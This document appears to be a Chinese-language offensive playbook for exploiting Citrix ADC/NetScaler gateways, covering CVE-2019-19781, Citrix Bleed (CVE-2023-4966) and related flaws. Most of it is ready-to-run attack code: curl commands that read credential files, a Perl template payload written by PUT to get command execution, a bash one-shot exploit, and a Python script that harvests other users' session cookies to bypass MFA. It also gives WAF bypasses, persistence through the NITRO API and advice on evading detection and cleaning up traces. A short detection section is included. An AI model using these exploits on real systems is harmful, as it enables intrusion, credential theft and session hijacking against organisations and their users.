---
title: Citrix ADC / NetScaler 漏洞利用
categories: ["web"]
topics: ["Citrix ADC 路径遍历", "Citrix Bleed 会话泄露", "NetScaler 未授权 RCE", "SSL VPN 网关攻击面"]
signals: ["citrix", "netscaler", "citrix adc", "vpns", "citrix bleed"]
load_when: 目标出现 Citrix ADC/NetScaler 登录门户、/vpn/ 路径、NSC_ 会话 Cookie 或 nmas 相关端点时加载
---

# Citrix ADC / NetScaler 漏洞利用

> **适用版本**：NetScaler ADC / Gateway 10.5 – 14.1（各 CVE 影响区间不同，见核心知识点）；ADC 13.1 / 14.1 为当前主流
> **最后更新**：2026-12-06
> **覆盖**：CVE-2019-19781（路径遍历→模板注入→RCE）、CVE-2023-3519（未授权 RCE）、CVE-2023-4966（Citrix Bleed）、版本指纹、/vpn/ 端点探测、利用链与检测
> **参考**：Citrix 官方安全公告、NVD、公开 PoC 与红队笔记（详见文末）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：页面标题含 `Citrix Gateway` / `NetScaler`，登录表单 POST 到 `/p/tmlogin` 或 `/vpn/tmindex.html`，Cookie 出现 `NSC_` 前缀（如 `NSC_AAAC`、`NSC_TASS`），响应头有 `Via: NS-CACHE-10.0`。

5 分钟命令清单（bash）：

```bash
# 1. 基础指纹：标题、Server 头、Cookie
curl -sk -i https://TARGET/ | grep -Ei 'citrix|netscaler|NSC_|via: NS-CACHE'
# 2. vpn 入口探测（关键）
for p in /vpn/ /vpn/index.html /vpn/tmindex.html /logon/LogonPoint/tmindex.html; do
  echo "== $p"; curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "https://TARGET$p"; done
# 3. CVE-2019-19781 特征路径
curl -sk -o /dev/null -w '%{http_code}\n' "https://TARGET/vpn/../vpns/cfg/smb.conf"
# 4. CVE-2023-4966 特征：超长 Host 头是否使响应变长（泄露内存）
curl -sk -o /dev/null -w '%{size_download}\n' -H 'Host: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa' https://TARGET/oauth/idp/.well-known/openid-configuration
# 5. 管理面暴露检查
curl -sk -o /dev/null -w '%{http_code}\n' https://TARGET/nitro/v1/config/
```

| 现象 | 推断 |
| --- | --- |
| `/vpn/../vpns/cfg/smb.conf` 返回 200 且含 `[global]` | 存在 CVE-2019-19781 路径遍历，可直接读文件 |
| `/vpn/` 302 到 `/vpn/tmindex.html` 且页面含 `Citrix Gateway` | Gateway 模式，认证绕过类 CVE 候选 |
| 长 Host 头响应体显著变大且含二进制碎片 | CVE-2023-4966（Citrix Bleed）内存泄露可用 |
| `/nitro/v1/config/` 返回 JSON 而非 403 | NITRO API 暴露，凭据/配置可读 |
| 407/403 但 `/vpn/pluginlog` 可访问 | 老版本未修补，优先试 19781 |

## 核心知识点

### CVE-2019-19781：路径遍历 + 模板注入到 RCE
未授权访问 `/vpn/../vpns/` 目录下的 XML 模板与配置。核心利用不是单纯读文件，而是**向可写目录投放模板**再触发解析：
- 可读：`/vpn/../vpns/cfg/smb.conf`（含 LDAP/明文域凭据）、`/vpn/../vpns/portal/scripts/newbm.pl`
- 可写并会被 Perl 模板引擎执行的路径：`/vpn/../vpns/portal/scripts/<name>.pl`，内容是 Perl 片段，被 `[% ... %]` 包裹后由 `template.pl` 解析
- 触发点：请求 `/vpn/../vpns/portal/<name>.pl`（或 `portal/scripts/` 前置），Perl 代码在 `nsppe`/`httpd` 上下文以 `nobody` 执行

典型 Perl payload（回连）：
```perl
[% template.new({'BLOCK'='print `id`'}) %]
```
注意反引号被模板引擎透传，`print` 为 Perl 内建，实际执行系统命令。

### CVE-2023-3519：未授权 RCE（栈溢出/表单处理）
影响 ADC 13.0 < 13.0-91.13、13.1 < 13.1-49.15、14.1 < 14.1-8.50 等（**需按官方公告核对精确版本**）。Gateway 配置了 SAML/认证策略时可未授权触发。公开利用多为堆栈覆盖写 `webs` 进程，落 `php`/`perl` webshell 到 `/var/vpn/themes/`。校验方式：`curl -sk https://TARGET/vpn/../vpns/` 不报错 + 版本 banner 命中区间（仅推测，需实测）。

### CVE-2023-4966（Citrix Bleed）：会话令牌泄露
`/oauth/idp/.well-known/openid-configuration` 与 `/oauth/idp/userinfo` 在处理超长 `Host` 头时越界读取，把内存（含其他用户 `NSC_AAAC`/`NSC_TASS` 会话 Cookie）回显在响应体。特征：请求头长度 > 一定阈值（常见 PoC 用 ~24KB Host），响应体超出正常长度且含 `\x00` 与 Cookie 样式字符串。拿到会话 Cookie 后直接 `Cookie: NSC_AAAC=<leak>` 复用会话，绕过 MFA（**已验证的公开行为**）。影响 13.1 < 13.1-49.15、14.1 < 14.1-8.50。

### 版本与端点指纹
- `/vpn/../vpns/cfg/` 目录可列（老版本）泄露 `ns.conf` 片段
- `/nitro/v1/config/nsversion` 返回 JSON 版本（需认证，认证后必查）
- 静态资源 `/vpn/js/gateway.js`、`/logon/themes/Default/...` 的 `Last-Modified` 可粗判版本
- 管理口 443 与 Gateway 口常同端口；`/menu/neo` 为经典管理界面

### 凭据与会话落盘位置（横向关键）
- `/nsconfig/ns.conf`：全量配置，含 LDAP bind 密码、StoreFront 凭据
- `/var/vpn/vpnglobal.ini`、`/var/netscaler/logon/LogonPoint/...`：门户配置
- `smb.conf`：CVE-2019-19781 的第一目标，含域账号
- 会话在内存与 `/var/netscaler/aaad/` 下，Citrix Bleed 泄露的是运行时内存而非磁盘

### 检测视角
- 日志：`/var/log/ns.log` 中 `template.pl` 异常调用、`/vpn/../` 序列（URL 归一化前）
- 网络：短时间内大量长 Host 头请求 `/oauth/idp/*`（Citrix Bleed 扫描特征）
- 主机：`/var/vpn/themes/` 下新增 `.php`/`.pl` 文件、`netscaler` 用户异常子进程

**端点速查表（按 CVE 归属）**
| 端点 | 归属 CVE | 认证 | 用途 |
| --- | --- | --- | --- |
| `/vpn/../vpns/cfg/smb.conf` | 2019-19781 | 无 | 读域凭据 |
| `/vpn/../vpns/portal/scripts/<x>.pl` | 2019-19781 | 无 | 投放/触发模板 |
| `/vpn/../vpns/portal/scripts/newbm.pl` | 2019-19781 | 无 | 参考现有模板语法 |
| `/oauth/idp/.well-known/openid-configuration` | 2023-4966 | 无 | 内存泄露入口 |
| `/oauth/idp/userinfo` | 2023-4966 | 无 | 泄露备用端点 |
| `/p/u/doAuthentication.do` | 2025-5777 | 无 | `login` 参数越界读 |
| `/nitro/v1/config/nsversion` | — | 需要 | 精确版本 |
| `/nitro/v1/config/systemuser` | — | 需要 | 枚举本地账号 |
| `/vpn/tmindex.html` | — | 无 | Gateway 门户指纹 |
| `/menu/neo` | — | 需要 | 经典管理界面 |

读表方式：先用「认证=无」的行做未授权探测，再对命中项按核心知识点展开利用；`/nitro/` 行仅在已获会话或凭据后才尝试，避免无谓的 401 噪声。

## 攻击链与解题流程

### Step 1：确认产品与版本区间
**目的**：把目标钉到具体 CVE，而不是盲打。
**命令**：
```bash
curl -sk -D- https://TARGET/ -o /dev/null | head -20
curl -sk https://TARGET/vpn/ | head -40
nmap -Pn -p443 --script ssl-cert,http-title TARGET
```
**前提**：能直连 443/80。
**失败分支**：返回通用 403/重置 → 试 HTTP、试其他端口（8080/4443）、试 SNI 指定域名。

### Step 2：验证路径遍历（CVE-2019-19781）
**目的**：确认 `/vpn/../vpns/` 穿越可用。
**命令**：
```bash
curl -sk 'https://TARGET/vpn/../vpns/cfg/smb.conf' | head
curl -sk 'https://TARGET/vpn/../vpns/portal/scripts/newbm.pl' | head
```
**前提**：目标未打 19781 补丁。
**失败分支**：404/400 → 尝试编码变体 `%2e%2e%2f`、双写 `..%2f..%2f`、`/vpn/..%2f..%2fvpns/`；被 WAF 拦则换 HTTP/1.0 与去 Host。

### Step 3：投放并触发模板（RCE）
**目的**：从读文件升级为命令执行。
**命令**：
```bash
# 写 payload（PUT 到可写模板路径）
curl -sk -X PUT 'https://TARGET/vpn/../vpns/portal/scripts/ctf.pl' \
  --data-binary '[% template.new({"BLOCK"="print \`id\`"}) %]'
# 触发
curl -sk 'https://TARGET/vpn/../vpns/portal/ctf.pl'
```
**前提**：`/vpns/portal/scripts/` 可写、模板引擎启用。
**失败分支**：PUT 返回 405 → 试 POST + `X-HTTP-Method-Override: PUT`；模板不执行 → 换 `BLOCK` 名与外层 `template.new` 语法，或改用读 `ns.conf` 拿凭据走管理面。

### Step 4：Citrix Bleed 抢会话
**目的**：绕 MFA 拿到已认证会话。
**命令**：
```bash
python3 citrixbleed.py -u https://TARGET -c 200   # 循环泄露，正则提取 NSC_*
curl -sk -H 'Cookie: NSC_AAAC=<leaked>' https://TARGET/vpn/  # 验证会话
```
**前提**：`/oauth/idp/` 端点存在且未修补。
**失败分支**：响应无增长 → Host 头不够长或目标已过滤；泄露全是自己的会话 → 加大请求量并等待真实用户流量；会话立即失效 → 目标轮换了密钥，需重复抢。

### Step 5：横向与持久化
**目的**：从网关跳到内网。
**命令**：
```bash
# 用泄露会话访问已认证资源
curl -sk -H 'Cookie: NSC_AAAC=<leaked>' https://TARGET/vpn/pluginlog
# 读配置拿 LDAP/StoreFront 凭据
curl -sk 'https://TARGET/vpn/../vpns/cfg/smb.conf'
# 枚举内网资源（经会话）
curl -sk -H 'Cookie: NSC_AAAC=<leaked>' 'https://TARGET/vpn/resources/...'
```
**前提**：已有有效会话或配置文件读取。
**失败分支**：凭据无效 → 密码可能被加密存储（`ns.conf` 中 `-password` 为密文），需在设备上解或改走会话复用。

## 常见变体与绕过

- **路径遍历编码变体**：`..%2f`、`%2e%2e/`、`..;/`、`/.%2e/`；Tomcat 式 `..%5c` 在 Windows 后端可能生效（ADC 为 FreeBSD，通常无效）
- **方法绕过**：GET 被拦改 PUT/POST；`X-Original-URL`、`X-Rewrite-URL` 头在老版本有解析差异
- **模板语法变体**：`[% ... %]` 内可用 `template.new({'BLOCK'='...'})`、`$ENV{...}` 读环境、`system()` 直接执行
- **Citrix Bleed 变体**：不同端点 `/oauth/idp/userinfo`、不同头（`Host` vs `Authorization`）在补丁不完整时仍可触发；部分 PoC 用 `--path` 参数
- **CVE-2023-3519 变体**：需 Gateway 配置 SAML；纯 AAA 模式不可触发，先探测 `/saml/` 与 `/cgi-bin/` 行为
- **WAF 绕过**：分块传输、HTTP/2 降级、URL 大小写混写、在 `../` 中插入 `%00`（老版本 FreeBSD 下截断）

## 工具与脚本模板

### 依赖与版本
| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | ≥7.68 | 手工验证与投递 |
| nmap | ≥7.90 | 端口与服务指纹 |
| nuclei | ≥3.0 | 模板化扫描（含 CVE 模板） |
| python3 | ≥3.8 | Citrix Bleed 泄露脚本 |
| metasploit | ≥6.3 | `exploit/freebsd/http/citrix_dir_traversal_rce` |

### 模板 1：CVE-2019-19781 一键验证 + 读配置
```bash
#!/usr/bin/env bash
# usage: ./c19781.sh https://TARGET
T="$1"
echo "[*] smb.conf:"; curl -sk "$T/vpn/../vpns/cfg/smb.conf" | head -20
echo "[*] newbm.pl:";  curl -sk "$T/vpn/../vpns/portal/scripts/newbm.pl" | head -5
echo "[*] put payload:"; curl -sk -o /dev/null -w '%{http_code}\n' -X PUT \
  "$T/vpn/../vpns/portal/scripts/x.pl" \
  --data-binary '[% template.new({"BLOCK"="print \`id\`"}) %]'
echo "[*] trigger:"; curl -sk "$T/vpn/../vpns/portal/x.pl"
```

### 模板 2：Citrix Bleed 泄露提取
```python
#!/usr/bin/env python3
import re, sys, requests, urllib3
urllib3.disable_warnings()
T = sys.argv[1]; N = int(sys.argv[2]) if len(sys.argv) > 2 else 100
h = "a" * 24576
pat = re.compile(rb'(NSC_[A-Z]+=[^;\x00\s]{4,})')
seen = set()
for i in range(N):
    try:
        r = requests.get(T + "/oauth/idp/.well-known/openid-configuration",
                         headers={"Host": h}, verify=False, timeout=10)
        for m in pat.findall(r.content):
            s = m.decode(errors="ignore")
            if s not in seen:
                seen.add(s); print(s)
    except Exception as e:
        pass
print(f"[*] total unique: {len(seen)}")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `/vpn/../vpns/` 当普通目录扫描 | 目录爆破全 404 但手工 curl 200 | 用 `curl --path-as-is` 避免客户端归一化 `../` |
| 用 GET 写模板 | 返回 405 或空 200 但文件未生成 | 换 PUT + `--data-binary`，再 GET 回读确认内容 |
| 认为 Citrix Bleed 泄露的一定是有效会话 | 拿到 `NSC_AAAC` 但访问 302 回登录页 | 用 `curl -b` 带 Cookie 请求 `/vpn/`，看是否出现用户名 |
| Host 头过短导致无泄露 | 响应体大小与普通请求相同 | 逐步加大到 16KB/24KB，比较 `size_download` 差值 |
| 混淆 19781 与 3519 的路径 | 投模板成功但 3519 校验失败 | 19781 看 `/vpns/` 可读；3519 看版本 banner 是否在区间 |
| 忽略 `nodeprecated` 补丁不完整 | 部分端点仍可穿越 | 逐个试 `/vpns/cfg/`、`/vpns/portal/`、`/vpn/portal/` |

## 进阶方向

- **模板引擎深挖**：`template.pl` 与 `newbm.pl` 的完整语法，构造无回显盲执行（写文件到 `/netscaler/portal/` 再读）
- **CVE-2023-3519 的精确触发条件**：SAML 策略、`webs` 进程堆布局，公开分析有限，需自建 ADC 虚拟机复现（**仅推测**）
- **Citrix Bleed 2（CVE-2025-5777）**：`/p/u/doAuthentication.do` 的 `login` 参数越界读，与 4966 同类但不同端点，值得跟进
- **NITRO API 滥用**：认证后 `PUT /nitro/v1/config/...` 可改策略、加本地用户，形成持久化
- **检测规避**：会话抢取后低频请求，避免触发 `AAA` 并发限制；模板投放后立即清理 `scripts/` 目录

## 参考来源

1. Citrix 安全公告 CVE-2019-19781 — https://support.citrix.com/article/CTX267027（访问于 2026-12-06）
2. NVD CVE-2019-19781 — https://nvd.nist.gov/vuln/detail/CVE-2019-19781（访问于 2026-12-06）
3. Citrix Bleed 公告 CTX579459 — https://support.citrix.com/article/CTX579459（访问于 2026-12-06）
4. NVD CVE-2023-4966 — https://nvd.nist.gov/vuln/detail/CVE-2023-4966（访问于 2026-12-06）
5. NVD CVE-2023-3519 — https://nvd.nist.gov/vuln/detail/CVE-2023-3519（访问于 2026-12-06）
6. CISA 关于 Citrix Bleed 的联合公告 — https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-323a（访问于 2026-12-06）
7. Project Discovery nuclei 模板库 — https://github.com/projectdiscovery/nuclei-templates（访问于 2026-12-06）
8. Metasploit citrix_dir_traversal_rce 模块 — https://github.com/rapid7/metasploit-framework（访问于 2026-12-06）
9. Citrix ADC 版本与补丁矩阵 — https://support.citrix.com/s/article/CTX280945（访问于 2026-12-06）
